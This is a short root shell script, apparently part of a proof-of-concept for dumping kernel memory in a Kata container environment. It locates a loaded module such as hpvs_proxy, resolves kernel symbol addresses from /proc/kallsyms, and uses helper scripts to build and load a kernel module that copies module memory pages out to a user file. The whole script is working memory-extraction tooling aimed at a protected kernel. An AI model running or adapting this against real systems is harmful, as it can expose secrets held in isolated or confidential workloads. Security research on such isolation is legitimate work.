#!/bin/sh
# root: 从「模块基址+偏移」开始拷 N 页（给 hpvs_proxy 这类只 dump 到一半的模块补洞）
set -e
cd /home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc || exit 1
N=${1:-hpvs_proxy}; OFF=${2:-0xb000}; NP=${3:-8}; OUT=${4:-logs/px_${N}_r.bin}
SRC=$(awk -v n="$N" '$1==n{print $6}' /proc/modules)
[ -n "$SRC" ] || { echo "无模块 $N（或非 root）"; exit 1; }
g(){ grep -w "$1" /proc/kallsyms | awk '$2=="T"||$2=="t"{print $1; exit}'; }
KM=$(g kmalloc); [ -n "$KM" ] || KM=$(g __kmalloc); CF=$(g copy_from_kernel_nofault); CU=$(g copy_to_user); [ -n "$CU" ] || CU=$(g _copy_to_user)
START=$(python3 -c "print(hex(int('$SRC',16)+$OFF))")
echo "模块=$N base=$SRC off=$OFF($OFF) start=$(printf '0x%x' $START) pages=$NP"
echo "符号 kmalloc=$KM cfkn=$CF ctou=$CU"
python3 mkdump4.py "$(printf '0x%x' $START)" "$NP" 0x30000000 "0x$KM" "0x$CF" "0x$CU" "$PWD/logs/pxr.ko"
python3 doload.py "$PWD/logs/pxr.ko" "$OUT" "$((NP*4096))"
